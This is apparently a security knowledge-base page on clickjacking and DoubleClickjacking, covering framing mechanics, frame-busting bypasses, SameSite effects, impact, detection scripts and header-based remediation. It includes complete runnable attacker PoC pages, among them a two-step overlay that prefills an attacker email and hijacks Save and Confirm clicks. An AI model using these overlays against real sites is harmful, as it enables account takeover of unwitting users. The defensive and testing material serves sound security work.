# Clickjacking

Clickjacking — also called *UI redressing* — loads a target application inside a frame that the victim cannot see, positions it under attacker-controlled bait, and converts the victim's clicks, keystrokes and drags into authenticated actions on the framed site.

> [!warning] Authorized use only
> Every technique on this page drives a real user's authenticated session against a real application. Frame, overlay and click-hijack only systems you own or that are named in a signed engagement scope. Host proof-of-concept pages on infrastructure you control, target only test accounts you have been given, and destroy the PoC when the engagement ends.

---

## Overview

Clickjacking is a **confused-deputy** attack, not an injection attack. The [[Same-Origin-Policy]] still holds: the attacker's page cannot read a single byte out of the cross-origin frame, cannot see the DOM, and cannot read the response. What the attacker *can* do is position that frame with pixel precision and make the user's pointer land on a specific element inside it. The browser then issues the resulting request from the target's own origin, with the target's own cookies, its own `Origin`/`Referer`, and its own freshly issued anti-CSRF token.

That last point is why clickjacking survives defences that stop [[Cross-site-Request-Forgery-(CSRF-XSRF)]]:

| Defence | Stops CSRF? | Stops clickjacking? | Why |
| --- | --- | --- | --- |
| Synchronizer CSRF token | Yes | **No** | The framed page is genuinely rendered and carries a valid token |
| `Origin` / `Referer` validation | Yes | **No** | The request originates from the target's own page |
| Double-submit cookie | Yes | **No** | Both halves are legitimately present in the frame |
| Re-authentication / typed confirmation | Partly | **Yes** | The attacker cannot supply text the user did not intend to type |
| `frame-ancestors` / `X-Frame-Options` | No | Yes, against *framed* clickjacking — **no** against [DoubleClickjacking](#doubleclickjacking-2024-no-framing-required) | The page never renders in the frame at all — but DoubleClickjacking never frames anything, so this control has nothing to block |

> [!warning] This table describes framed clickjacking only
> [DoubleClickjacking](#doubleclickjacking-2024-no-framing-required), below, defeats every row in this table simultaneously: it never puts the target in a frame, so `frame-ancestors`/`X-Frame-Options` have nothing to act on, and the forged action executes as a genuine top-level, first-party navigation, so CSRF tokens, `Origin`/`Referer` checks, and `SameSite` cookies all pass legitimately. Read the dedicated section before treating a framing header as a complete answer to "is this page protected from click-based attacks."

The term was coined in 2008 by Robert Hansen and Jeremiah Grossman; OWASP catalogues it as a *UI redress attack*.

**Preconditions for a working attack:**

1. The target page renders inside a cross-origin frame — no `Content-Security-Policy: frame-ancestors`, no `X-Frame-Options`.
2. The victim's browser attaches credentials to the framed load. With cookie auth this means the session cookie is not restricted by `SameSite` (see [What SameSite changed](#what-samesite-changed)); with token-in-`localStorage` auth it is automatic.
3. The dangerous action is reachable in a small, predictable number of clicks whose on-screen geometry the attacker can reproduce.
4. The action is not gated on something the attacker cannot supply — typed text, a password re-prompt, a CAPTCHA, a WebAuthn touch.

---

## Framing mechanics and the transparent overlay

The whole attack rests on three CSS properties:

- `opacity` — an `<iframe>` at `opacity: 0` is invisible but still receives pointer events.
- `z-index` — the invisible frame must sit *above* the visible bait so it wins the hit test.
- `pointer-events` — set to `none` on the decoy so clicks pass straight through to the frame.

The following is a complete, runnable attacker page. Serve it from a host you control (`python3 -m http.server 8000` is enough) and point `--target` at your lab application.

```html
<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="utf-8">
<title>Claim your free voucher</title>
<style>
  :root {
    /* Calibration knobs — tune these until the bait sits on the real button */
    --frame-x: -412px;   /* horizontal shift of the iframe */
    --frame-y: -298px;   /* vertical shift of the iframe */
    --frame-w: 1280px;
    --frame-h: 900px;
    --opacity: 0.0;      /* set to 0.35 while calibrating, 0.0 to attack */
  }
  html, body { margin: 0; height: 100%; font-family: system-ui, sans-serif; }
  #decoy {
    position: absolute; inset: 0;
    background: #111827; color: #f9fafb;
    display: flex; flex-direction: column;
    align-items: center; justify-content: center;
    /* Critical: the decoy must not swallow the click */
    pointer-events: none;
    z-index: 1;
  }
  #bait {
    margin-top: 24px; padding: 14px 42px;
    background: #16a34a; color: #fff;
    border-radius: 8px; font-size: 20px; font-weight: 600;
  }
  #target {
    position: absolute;
    left: var(--frame-x);
    top:  var(--frame-y);
    width:  var(--frame-w);
    height: var(--frame-h);
    border: 0;
    opacity: var(--opacity);
    /* Above the decoy, so the hit test resolves to the frame */
    z-index: 2;
  }
</style>
</head>
<body>
  <div id="decoy">
    <h1>You have won a &pound;50 voucher</h1>
    <p>One click to claim. No signup required.</p>
    <div id="bait">Claim now</div>
  </div>

  <iframe id="target"
          src="https://target.lab.local/account/settings"
          sandbox="allow-forms allow-scripts allow-same-origin"></iframe>
</body>
</html>
```

Two details in that markup do real work:

- `pointer-events: none` on `#decoy` means the bait button is a picture, not a button. Every click resolves to whatever is under the cursor in `#target`.
- The `sandbox` attribute is deliberate — it neutralises any frame-busting script inside the target. That is explained under [The frame-busting arms race](#the-frame-busting-arms-race).

### Calibration

Alignment is the only fiddly part. Work iteratively:

1. Set `--opacity: 0.35` so both layers are visible at once.
2. Load the target directly in another tab at the **same viewport size** and note where the real control sits.
3. Nudge `--frame-x` / `--frame-y` in the DevTools style panel until the real control sits exactly under the bait.
4. Set `--opacity: 0` and confirm the click still fires.

Useful levers when the target moves under you:

```html
<!-- Scroll the frame to a known anchor so vertical position is deterministic -->
<iframe src="https://target.lab.local/account/settings#danger-zone"></iframe>

<!-- Shrink a wide app so the whole control fits a small viewport -->
<iframe style="transform: scale(0.5); transform-origin: 0 0;"
        width="2560" height="1800"
        src="https://target.lab.local/account/settings"></iframe>
```

Responsive layouts are the attacker's friend: pick the breakpoint that puts the dangerous control in the most stable position, then force the iframe to that width.

---

## Multi-step clickjacking

Real destructive actions usually sit behind a confirmation dialog. The attacker answers this by moving the frame between clicks, so the same physical bait button hits a different element each time.

Two things make this reliable:

- **Prefill via query parameters.** If the target renders `?email=` or `?to=` into a form, the attacker supplies the value in the `src` and only needs the user to click *Submit*.
- **A click counter** on the attacker page that repositions the frame after each click.

```html
<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="utf-8">
<title>Two-step captcha</title>
<style>
  html, body { margin: 0; height: 100%; font-family: system-ui, sans-serif; background:#0f172a; color:#e2e8f0; }
  #decoy { position:absolute; inset:0; display:grid; place-content:center; text-align:center; pointer-events:none; z-index:1; }
  #bait  { margin:24px auto 0; padding:14px 40px; background:#2563eb; border-radius:8px; font-weight:600; }
  #target { position:absolute; border:0; opacity:0; z-index:2; width:1280px; height:900px; }
</style>
</head>
<body>
  <div id="decoy">
    <h1>Human verification</h1>
    <p id="prompt">Step 1 of 2 &mdash; click the button to continue.</p>
    <div id="bait">Continue</div>
  </div>

  <!-- Step 1 target: the email field is prefilled from the URL, so only Save must be clicked -->
  <iframe id="target"
          src="https://target.lab.local/account/email?address=attacker%40evil.test"></iframe>

<script>
// Offsets discovered during calibration, one entry per step.
const STEPS = [
  { x: -389, y: -412, prompt: 'Step 2 of 2 — one more click.' },  // "Save" button
  { x: -455, y: -536, prompt: 'Verified. Thank you.'          }   // "Confirm" in the modal
];

const frame  = document.getElementById('target');
const bait   = document.getElementById('bait');
const prompt = document.getElementById('prompt');
let step = 0;

function place() {
  const s = STEPS[Math.min(step, STEPS.length - 1)];
  frame.style.left = s.x + 'px';
  frame.style.top  = s.y + 'px';
}
place();

// The click lands on the frame, not here — so listen on the window and
// advance the geometry immediately afterwards, ready for the next click.
window.addEventListener('click', () => {
  step++;
  if (step < STEPS.length) {
    prompt.textContent = STEPS[step - 1].prompt;
    // Give the framed app a moment to render its confirmation modal.
    setTimeout(place, 400);
  } else {
    prompt.textContent = 'Verified. Thank you.';
    bait.style.display = 'none';
  }
});
</script>
</body>
</html>
```

The same pattern extends to keystrokes: an invisible frame focused on a text input turns a "type the word you see" game on the decoy into text entered in the target application.

---

## Drag-and-drop and other UI-redress variants

Paul Stone's *Next Generation Clickjacking* (Black Hat Europe 2010, Context Information Security) moved the class beyond single clicks by abusing the HTML5 drag-and-drop API: because a drag carries a data payload across documents, a victim dragging a decoy object could be made to drop attacker-chosen text into a form on a framed site, or to drag content *out* of a framed page into an attacker-readable drop target.

```html
<!-- Sketch of the injection direction: the user drags the "puzzle piece",
     the dataTransfer payload is attacker-controlled, and the drop lands in
     a text field inside the invisible frame. -->
<div id="piece" draggable="true">Drag me into the box</div>
<script>
document.getElementById('piece').addEventListener('dragstart', e => {
  e.dataTransfer.setData('text/plain', 'attacker@evil.test');
});
</script>
```

> [!note]
> Browsers have repeatedly tightened cross-origin drag-and-drop behaviour since 2010, and the exact rules differ between Chromium, Gecko and WebKit. Treat drag-and-drop clickjacking as **environment-dependent**: verify it hands-on in the specific browser and version in scope rather than assuming the 2010 results still hold.

Related variants worth knowing by name:

- **Cursorjacking** — a fake cursor is drawn at an offset from the real one, so the user aims at the wrong pixel. Pointer Lock is the usual primitive; browsers now gate Pointer Lock behind user activation and a visible notification, and `<iframe sandbox>` requires `allow-pointer-lock`.
- **Likejacking** — the specific case of framing a social-network "like"/"follow" widget, historically the most common in-the-wild use.
- **Tapjacking** — the touch equivalent on mobile, studied by Rydstedt et al. in *Framing Attacks on Smart Phones and Dumb Routers*, where a double-tap-to-zoom gesture is used to hide the alignment problem.
- **Filejacking** — framing a file-picker flow so a drag or click selects a file the user did not intend to upload.

---

## DoubleClickjacking (2024): no framing required

Paulos Yibelo's December 2024 write-up, *"DoubleClickjacking: A New Era of UI Redressing,"* describes an attack that produces the same authenticated-click outcome as classic clickjacking **without ever framing the target**. Because the whole premise of `frame-ancestors`/`X-Frame-Options` is "block the page from rendering inside someone else's frame," DoubleClickjacking sidesteps that control category entirely.

### Mechanism

1. The attacker's page opens a **new window** — this can happen without prior user interaction (a common way `window.open()` is triggered on page load or on an early, innocuous first click) — and displays a prompt in it, disguised as something ordinary such as a "double-click to verify you're human" captcha step.
2. That new window immediately navigates the **opener** (the original, parent tab) to the sensitive target page via `window.opener.location`, hidden underneath the prompt window.
3. The user is invited to double-click. The exploit hangs its close handler on the `mousedown` event rather than `click` — `mousedown` fires the instant the button goes down, before the browser has finished resolving a full click. So **the first click's `mousedown`** closes the prompt window immediately, exposing whatever real control now sits underneath at that exact screen position (because the parent tab already navigated to the sensitive page in step 2). **The second click** — the same physical double-click gesture the user was invited to perform — lands on that now-exposed control and authorizes or executes it.

The author's own framing of why this defeats assumptions: *"Most webapps and frameworks assume that only a single forced click is a risk."* DoubleClickjacking targets the ordinary double-click gesture instead of trying to force a single click through a frame.

Windows can also be sized to cover the entire browser viewport, so the opener's navigation can be hidden even across what looks like a tab switch, not just within a small popup.

### Why the standard defences do not apply

- **No framing occurs at any point.** The target page is loaded as a genuine, ordinary top-level navigation of the opener tab — there is no `<iframe>` for `frame-ancestors`/`X-Frame-Options` to block, so this table's "stops clickjacking? Yes" row for framing headers does not hold for this technique.
- **`SameSite` cookies are sent normally.** A top-level, first-party navigation is exactly the case `SameSite=Lax`/`Strict` cookies are designed to allow — see [What SameSite changed](#what-samesite-changed) above; the exclusion that protects against *framed* navigations does not apply here because there is no frame.
- **CSRF tokens and `Origin`/`Referer` validation pass legitimately**, for the same reason they pass classic clickjacking: the request genuinely originates from the target's own, correctly-rendered page.

### Attack scenarios described in the source

- **OAuth/API permission grants** — described by the author as the headline impact, framed as enabling "account takeovers in almost every site that supports OAuth," since revoking access after the fact is of limited use once a malicious app has already acted on the authorization it was granted. The source references screenshots demonstrating this against Salesforce and Slack; **those screenshots were not independently extracted or verified for this note** — treat the specific-vendor claims as the author's own account rather than independently confirmed here.
- **One-click account changes** — disabling security settings, account deletion, initiating money transfers, in each case relying on the same double-click-exposes-the-real-control mechanic.
- **Browser extensions** — crypto-wallet transaction/dApp-authorization approval, or disabling a VPN extension to expose the victim's real IP.
- **Mobile "DoubleTap" variant** — described as a mobile analogue of the same idea, without the level of technical detail given for the desktop case.

### Proposed mitigations

The source proposes two layers:

1. **Client-side script**, deployable today: disable `form button` and `form input[type=submit]` elements by default, and only re-enable them after a genuine `mousemove` event or a `Tab` keydown has been observed on the page — gated behind `window.matchMedia("(hover: hover)")` so touch-only devices (which do not generate `mousemove`) are not broken. The intuition is that an attack relying on a rapid double-click from a freshly-opened popup will not have produced the qualifying prior mouse movement or keyboard tab, whereas a normal user interacting with the page will have.
2. **A hypothetical future browser-level control** — the author suggests something analogous to a `Double-Click-Protection: strict` header or an extension of CSP, drawing an explicit parallel to the pre-`X-Frame-Options` era when the only available clickjacking defence was JavaScript frame-busting.

**Vendor response**, per the source, is deliberately non-specific: *"the results have been mixed. Most have chosen to address it while some have chosen not to,"* with no individual vendor named as having fixed or declined to fix the issue in response to this disclosure. Dropbox, Stripe, and GitHub are named in the source, but as **prior art already running a similar gesture-gating script** before this research, not as vendors who patched in response to it — that distinction is preserved here because the source itself does not claim credit for those sites' behaviour.

A follow-up referenced in the source (Jorian Woltjer) reportedly extends the technique to be triggerable by a click anywhere on the page rather than requiring the double-click gesture specifically; this follow-up was not independently fetched or verified for this note.

Source: Paulos Yibelo, ["DoubleClickjacking: A New Era of UI Redressing"](https://www.paulosyibelo.com/2024/12/doubleclickjacking-what.html) (the domain currently redirects to `evil.blog`; content verified consistent under both).

---

## The frame-busting arms race

Before framing headers existed, sites defended themselves with JavaScript **frame busters**:

```html
<script>
  // The canonical (and broken) frame buster
  if (top != self) { top.location = self.location; }
</script>
```

Rydstedt, Bursztein, Boneh and Jackson studied frame busting across the Alexa Top-500 in *Busting Frame Busting* (W2SP 2010) and reported that **every** implementation they examined could be circumvented in one way or another — some bypasses browser-specific, some cross-browser. The main techniques:

**1. Sandbox the frame (the modern, reliable bypass).** Per MDN, `<iframe sandbox>` without the `allow-top-navigation` token means the framed resource simply cannot navigate the top-level browsing context. Adding `allow-scripts` keeps the target's own JavaScript running so the page looks and behaves normally, while the buster's `top.location` assignment goes nowhere.

```html
<iframe sandbox="allow-forms allow-scripts allow-same-origin"
        src="https://target.lab.local/account/settings"></iframe>
```

`allow-top-navigation-by-user-activation` is the middle ground a legitimate embedder would use; the attacker omits both.

**2. Double framing.** The frame buster is written against `parent` rather than `top`:

```html
<!-- outer.html on evil.test -->
<iframe src="https://evil.test/inner.html"></iframe>
<!-- inner.html on evil.test -->
<iframe src="https://target.lab.local/account/settings"></iframe>
```

Rydstedt et al. showed that a buster of the form `parent.location = self.location` fails here, because the innermost document is not permitted to navigate a cross-origin `parent` and the assignment raises a security error instead of busting out.

**3. Cancelling the navigation with `onbeforeunload` + a `204` endpoint.** The attacker registers an unload handler and, when the buster tries to navigate, repeatedly points the top window at a URL that returns `204 No Content`. A `204` produces no document, so the navigation is abandoned and the original page — with the frame still in it — stays put. This was one of the cross-browser bypasses in the Stanford paper.

**4. Historical, browser-specific bypasses.** IE's `<iframe security="restricted">` disabled script in the frame outright; Chrome's and IE's old XSS filters could be tricked into *disabling* the frame-busting script by "detecting" it as a reflected payload. These are of archival interest only — the XSS filters and `security=` have been removed — but they illustrate the general failure mode: a defence that lives inside the attacker's document is not a defence.

The practical conclusion: **frame busting is a fallback, never the control.** If a site must ship one (for pre-CSP clients), the OWASP-recommended shape hides the body by default and only reveals it when the framing check passes, so failure of the script leaves a blank page rather than a clickable one:

```html
<style id="antiClickjack">body { display: none !important; }</style>
<script>
  if (self === top) {
    // Not framed — reveal the page.
    document.getElementById('antiClickjack').remove();
  } else {
    top.location = self.location;
  }
</script>
```

---

## X-Frame-Options vs CSP frame-ancestors

Both headers tell the browser whether a document may be embedded. They are **response headers only** — MDN warns explicitly that `<meta http-equiv="X-Frame-Options" content="deny">` has *no effect*, and the CSP `frame-ancestors` directive is likewise not supported in a `<meta>` element. A "fix" delivered in HTML is not a fix.

| | `X-Frame-Options` | `Content-Security-Policy: frame-ancestors` |
| --- | --- | --- |
| Status | Legacy; superseded | Current (CSP Level 2) |
| Values | `DENY`, `SAMEORIGIN` | `'none'`, `'self'`, host-source and scheme-source lists |
| Multiple allowed origins | No | Yes |
| Scheme / port / wildcard hosts | No | Yes (`https://*.partner.example`) |
| `ALLOW-FROM origin` | **Obsolete** — modern browsers ignore the whole header when they see it | n/a |
| Nested ancestors | `SAMEORIGIN` requires *all* ancestor frames to be same-origin | All ancestors are matched against the source list |
| Settable via `<meta>` | No | No |

**`frame-ancestors` wins when both are present.** CSP Level 2 states it directly:

> The `frame-ancestors` directive *obsoletes* the `X-Frame-Options` header. If a resource has both policies, the `frame-ancestors` policy SHOULD be enforced and the `X-Frame-Options` policy SHOULD be ignored.

Two consequences that matter on an engagement:

- A permissive `frame-ancestors` **silently overrides** a strict `X-Frame-Options`. `X-Frame-Options: DENY` alongside `Content-Security-Policy: frame-ancestors https://partner.example` means the page *is* framable from `partner.example`. Always read both headers together before concluding a page is protected.
- `frame-ancestors` is not covered by CSP's `default-src` fallback. Adding a CSP for XSS control does not add framing protection unless `frame-ancestors` is written out. See [[Client-Side-Attacks/Cross-Site-Scripting(XSS)/Content-Security-Policy|Content Security Policy]] for the full directive model and [[Content-Security-Policy-Bypass]] for how allowlists fail in general.

---

## What SameSite changed

The `SameSite` cookie attribute changed clickjacking economics more than any framing header did, because it attacks precondition 2 — credentials on the framed load.

Per MDN, `SameSite=Lax` sends the cookie cross-site only for **top-level navigations using a safe method**, and MDN calls out the exclusion explicitly: *"navigations inside `<iframe>` elements"* are not top-level navigations. So a `Lax` session cookie is **not** sent when `evil.test` frames `target.example`; the target renders logged-out, and there is no authenticated action to hijack. `Strict` behaves the same way for this purpose. Some browsers now apply `Lax` as the default when the attribute is absent — MDN notes this as browser-dependent, so it must be verified per browser, not assumed.

**Where SameSite does not save you:**

| Situation | Why the frame is still authenticated |
| --- | --- |
| `SameSite=None; Secure` | Explicitly opted into cross-site sending — common on sites with legitimate third-party embeds, SSO, or ad/analytics integrations |
| No `SameSite`, on a browser that does not default to `Lax` | Defaulting is browser-dependent; an old or non-defaulting engine still sends the cookie |
| Same-site, cross-origin framing | `a.example.com` framing `b.example.com` is *same-site* — cookies flow. An [[Cross-Site-Scripting(XSS)]] or subdomain takeover on any sibling gives a framing platform |
| Non-cookie authentication | A SPA holding a bearer token in the framed origin's own `localStorage`/IndexedDB is fully authenticated inside the frame — SameSite is irrelevant |
| HTTP Basic, TLS client certificates, Kerberos/NTLM | Not cookies; unaffected by `SameSite` |
| No authentication at all | Router/printer/IoT admin panels on the LAN, or an unauthenticated but state-changing endpoint |

Also note the **Lax-plus-POST allowance** MDN describes — when `Lax` is applied *as a default*, cookies are additionally sent on cross-site `POST` requests for the first two minutes after the cookie is set. That allowance applies to top-level navigations, not to frames, so it does not resurrect clickjacking; but it does matter for classic CSRF, covered in [[SameSite-Cookie-Bypass]].

The takeaway: **SameSite raises the bar; `frame-ancestors` is the control** — for *framed* clickjacking. Report a missing framing header as a finding even on a `SameSite=Lax` site, and demonstrate impact using whichever of the rows above applies.

> [!warning] SameSite does not stop DoubleClickjacking either
> [DoubleClickjacking](#doubleclickjacking-2024-no-framing-required) never frames the target, so this section's entire premise — that `SameSite` blocks credentials from being sent into a cross-site *frame* — does not apply to it. The target loads as a first-party, top-level navigation of the opener tab, exactly the case `SameSite=Lax`/`Strict` are designed to allow through. Do not cite `SameSite=Lax` as a mitigation for DoubleClickjacking in a report.

---

## Impact

| Scenario | What the attacker gains | Typical severity |
| --- | --- | --- |
| Change account email / recovery phone in one framed click | Full account takeover via password reset | Critical |
| Add an attacker OAuth app / API key / SSH key | Persistent access surviving password change | Critical |
| Approve an OAuth consent screen | Third-party access to the victim's data | High |
| Approve an OAuth consent screen via [DoubleClickjacking](#doubleclickjacking-2024-no-framing-required) (no framing header can block this variant) | Persistent third-party access; revocation after the fact does not undo actions the app already took | High |
| Transfer funds / confirm a payment (multi-step) | Direct financial loss | High |
| Toggle MFA off, or add an attacker MFA device | Removes the account's strongest control | High |
| Change privacy settings, publish a private post | Data exposure, reputational harm | Medium |
| Router / IoT admin panel: change DNS, open a port | Network-wide pivot, persistent MITM | High |
| Like/follow/subscribe ("likejacking") | Social amplification, fraud monetisation | Low |
| Framable page with no state-changing action | None in isolation — a hardening gap | Informational |

Severity here is driven entirely by **what the framed page can do in N clicks**, not by the missing header itself. A framable static marketing page is a hardening note; a framable account-settings page is a critical finding. Report the two differently.

---

## Detection

Framing headers are enforced by the browser, so header inspection tells you whether a page *should* be framable and a browser test tells you whether it *is*. Do both.

**1. Read both headers, on the sensitive endpoints — not just `/`.**

```bash
# Verified available: curl 
curl -s -D - -o /dev/null "https://target.lab.local/account/settings" \
  | grep -iE '^(x-frame-options|content-security-policy):'
```

Interpretation rules:

- `frame-ancestors` present  →  it governs; ignore `X-Frame-Options` entirely.
- `X-Frame-Options: ALLOW-FROM …`  →  the header is ignored by modern browsers; treat the page as **unprotected**.
- Header present on `/` but absent on `/account/settings`  →  finding. Framing protection applied at the front door only is the single most common real-world gap.
- Also test: error pages (`404`, `500`), legacy paths, `*.pdf`/file-download routes, API HTML responses, and any host that terminates TLS separately (a CDN edge rule may not cover an origin-served path).

**2. Sweep a URL list.**

```python
#!/usr/bin/env python3
"""Effective framing policy for URLs read one-per-line from stdin."""
import sys, re, urllib.request

def policy(url):
    req = urllib.request.Request(url, headers={"User-Agent": "framing-check/1.0"})
    try:
        with urllib.request.urlopen(req, timeout=10) as r:
            h = {k.lower(): v for k, v in r.headers.items()}
    except Exception as e:
        return f"ERROR {e}"
    fa  = re.search(r"frame-ancestors([^;]*)", h.get("content-security-policy", ""), re.I)
    xfo = h.get("x-frame-options", "").strip()
    if fa:                       # CSP2: frame-ancestors overrides X-Frame-Options
        return f"frame-ancestors:{fa.group(1).strip()}   (XFO ignored: {xfo or 'none'})"
    if not xfo:
        return "FRAMABLE - no frame-ancestors, no X-Frame-Options"
    if xfo.upper().startswith("ALLOW-FROM"):
        return f"FRAMABLE - obsolete '{xfo}' is ignored by modern browsers"
    return f"X-Frame-Options:{xfo}"

for line in sys.stdin:
    if line.strip():
        print(f"{line.strip()}\n    {policy(line.strip())}")
```

**3. Confirm in a real browser.** Headers can be stripped by a proxy or overridden per path in ways a script will not notice. Serve this next to the PoC page and open it in every engine in scope:

```html
<p id="verdict">testing…</p>
<iframe id="f" width="900" height="600" src="https://target.lab.local/account/settings"></iframe>
<script>
const f = document.getElementById('f'), v = document.getElementById('verdict');
// A blocked frame never fires load in Chromium/Gecko; a rendered one does.
f.addEventListener('load', () => v.textContent = 'LOADED — page is framable');
setTimeout(() => { if (v.textContent === 'testing…') v.textContent = 'BLOCKED'; }, 5000);
</script>
```

```bash
# Verified available: python3, firefox, chromium, google-chrome
python3 -m http.server 8000        # then browse http://127.0.0.1:8000/frametest.html
```

Check the browser console — a refused frame logs an explicit message naming the header that blocked it, which is the cleanest evidence to paste into a report. Repeat in Chromium **and** Firefox: engines have historically differed on nested-`SAMEORIGIN` handling.

**4. Confirm exploitability, not just framability.** A finding is only as strong as the action you can reach. Log in as a test user, build the overlay page from the section above, and screen-record the click landing on the real control. If the framed page renders logged-out because of `SameSite`, say so in the report and downgrade accordingly rather than claiming account takeover.

**5. Note what Burp and scanners do and do not tell you.** Passive scanners flag the missing header; they do not calibrate an overlay or prove a reachable action. Burp Suite's *Clickbandit* generates a PoC page from a recorded interaction and is the fastest way to produce report-quality evidence — but Burp is not installed in this environment (`command -v burpsuite` returns nothing here), so the hand-built PoC above is the portable path.

---

## Remediation

**1. Send `frame-ancestors` on every response that can render HTML.**

```http
Content-Security-Policy: frame-ancestors 'none'
```

Use `'self'` if the application frames itself, or an explicit allowlist for genuine embeds:

```http
Content-Security-Policy: frame-ancestors 'self' https://partner.example
```

Never use `frame-ancestors *`, and never allowlist an origin you do not control — an allowlisted origin with XSS or an abandoned subdomain is a framing platform. Treat the allowlist with the same suspicion as a CORS allowlist ([[Cross-Origin-Resource-Sharing-(CORS)]]).

**2. Keep `X-Frame-Options` alongside it for legacy clients — but keep the two consistent.**

```http
X-Frame-Options: DENY
Content-Security-Policy: frame-ancestors 'none'
```

Because `frame-ancestors` wins where both are understood, a mismatch is a policy bug, not defence in depth. Never use `ALLOW-FROM`; it is obsolete and causes browsers to ignore the header outright.

Reverse-proxy examples:

```nginx
# nginx — `always`, so error pages are covered too
add_header Content-Security-Policy "frame-ancestors 'none'" always;
add_header X-Frame-Options "DENY" always;
```

```php
<?php
// PHP — emit before any output
header("Content-Security-Policy: frame-ancestors 'none'");
header('X-Frame-Options: DENY');
```

Apply these at the edge **and** verify at the origin: a CDN rule that covers `/*` but is bypassed by a direct-to-origin hostname leaves the real gap.

**3. Set `SameSite` on session cookies as a second layer.**

```http
Set-Cookie: session=…; Path=/; HttpOnly; Secure; SameSite=Lax
```

Reach for `Strict` on the session cookie of an application with no third-party embedding needs. If a cookie genuinely must be `SameSite=None; Secure`, it is now a clickjacking-relevant cookie — document why, and make sure `frame-ancestors` is doing the work. Details in [[Cookie-Attributes]].

**4. Make dangerous actions un-clickjackable at the UI layer.** Framing headers can be misconfigured; interaction design is a durable backstop for the highest-value flows:

- Require **typed input** to confirm (retype the account name, enter the amount).
- Require **re-authentication** or a WebAuthn/passkey gesture for account-recovery changes, MFA changes, key creation and payments.
- Avoid single-click destructive actions and single-click OAuth consent.
- Do not prefill sensitive form fields from URL query parameters — that is what makes multi-step clickjacking a two-click attack instead of a ten-click one.

**5. Do not ship a frame buster as the primary control.** It is bypassable by sandboxing alone. If one is required for very old clients, use the hide-by-default pattern shown earlier so that script failure yields a blank page.

**6. Regression-test it.** Add the framing-header assertion to CI so a future routing change cannot silently drop the header from one path. The Python checker above works as a test fixture unchanged.

**7. Gate sensitive double-click/rapid-click flows against [DoubleClickjacking](#doubleclickjacking-2024-no-framing-required) specifically** — items 1–6 above are all framing-header or cookie-attribute controls and do not address it, since it never frames the target. Per Yibelo's source, disable submit controls by default and only re-enable them after a genuine `mousemove` or `Tab`-keydown has been observed (gated behind `window.matchMedia("(hover: hover)")` so touch input is not broken), and treat OAuth-consent and other single-authorization-click flows as the highest-priority targets for this specific control.

---

## References

- OWASP — *Clickjacking*: <https://owasp.org/www-community/attacks/Clickjacking>
- OWASP Cheat Sheet Series — *Clickjacking Defense*: <https://cheatsheetseries.owasp.org/cheatsheets/Clickjacking_Defense_Cheat_Sheet.html>
- PortSwigger Web Security Academy — *Clickjacking (UI redressing)*: <https://portswigger.net/web-security/clickjacking>
- G. Rydstedt, E. Bursztein, D. Boneh, C. Jackson — *Busting Frame Busting: a Study of Clickjacking Vulnerabilities on Popular Sites*, W2SP 2010: <https://seclab.stanford.edu/websec/framebusting/framebust.pdf>
- G. Rydstedt, B. Gourdin, E. Bursztein, D. Boneh — *Framing Attacks on Smart Phones and Dumb Routers: Tap-jacking and Geo-localization Attacks*: <https://seclab.stanford.edu/websec/framebusting/tapjacking.pdf>
- P. Stone — *Next Generation Clickjacking*, Black Hat Europe 2010 (Context Information Security): <https://www.contextis.co.uk/research/white-papers/clickjacking/>
- MDN — `X-Frame-Options` (values, obsolete `ALLOW-FROM`, `<meta>` has no effect): <https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/X-Frame-Options>
- MDN — CSP `frame-ancestors` (CSP Level 2, not supported in `<meta>`): <https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/Content-Security-Policy/frame-ancestors>
- W3C — *Content Security Policy Level 2*, §`frame-ancestors` (obsoletes `X-Frame-Options`): <https://www.w3.org/TR/CSP2/>
- MDN — `<iframe>` `sandbox` tokens (`allow-top-navigation`, `allow-top-navigation-by-user-activation`): <https://developer.mozilla.org/en-US/docs/Web/HTML/Reference/Elements/iframe>
- MDN — `Set-Cookie` `SameSite` (Lax excludes navigations inside iframes; Lax-plus-POST allowance): <https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/Set-Cookie>
- Paulos Yibelo — *"DoubleClickjacking: A New Era of UI Redressing"*, December 2024: <https://www.paulosyibelo.com/2024/12/doubleclickjacking-what.html>

---

## Related

- [[Cross-site-Request-Forgery-(CSRF-XSRF)]] — the sibling confused-deputy attack; CSRF tokens stop it but do nothing against framing.
- [[SameSite-Cookie-Bypass]] — how `SameSite` defaults and the Lax-plus-POST allowance are worked around, which decides whether a framed page is authenticated.
- [[Client-Side-Attacks/Cross-Site-Scripting(XSS)/Content-Security-Policy|Content Security Policy]] — the header that carries `frame-ancestors`, and why `default-src` does not cover it.
- [[Content-Security-Policy-Bypass]] — how permissive allowlists fail, including framing allowlists that trust a takeoverable origin.
- [[XS-Leaks]] — framing a target for measurement rather than for clicks; the same `frame-ancestors` control blocks both.
- [[Same-Origin-Policy]] — the rule that stops the attacker reading the frame, which is exactly why clickjacking is write-only.
- [[Html-Injection-IFrame]] — injecting a frame *into* a target page, the inverse of framing the target from outside.
- [[Cookie-Attributes]] — `SameSite`, `Secure` and `HttpOnly` on the session cookie that the framed request carries.
- [[Crypto-and-Configuration/HTTP-Security-Response-Headers/HTTP-Security-Response-Headers|HTTP Security Response Headers]] — where framing headers sit in the wider response-header hardening set.
